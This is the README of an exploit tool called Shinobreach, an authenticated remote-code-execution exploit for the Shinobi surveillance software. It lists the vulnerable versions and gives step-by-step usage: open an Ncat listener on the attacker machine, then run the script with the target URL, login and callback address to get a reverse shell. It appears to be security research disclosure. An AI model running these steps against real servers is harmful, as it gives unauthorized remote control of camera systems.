# Shinobreach 🥷💀

Low-level authenticated RCE in [Shinobi](https://shinobi.systems) on Linux. 

Versions <= [Days Before the Bonding+ commit ID e18f83357772f51db7add917689a64db268eff1b](https://gitlab.com/Shinobi-Systems/Shinobi/-/commit/e18f83357772f51db7add917689a64db268eff1b) are vulnerable.

![Demo](demo.gif)

## ▶️ Usage

Be sure to start a Ncat listener on your attacker machine prior to running the script:
```bash
nc -nlvp 4242
```

To run the script:
```bash
python3 shinobreach.py --target http://192.168.X.X:8080 --email user@shinobi.video --password pass --ip 192.168.X.X --port 4242
```

## ⚙️ Configuration

Included 'requirements.txt'

```
pip3 install -r requirements.txt
```

## 🗒️Blog Post

Click [here](https://www.ericholub.com/blog/shinobi-rce/) to read more about these vulnerabilities.
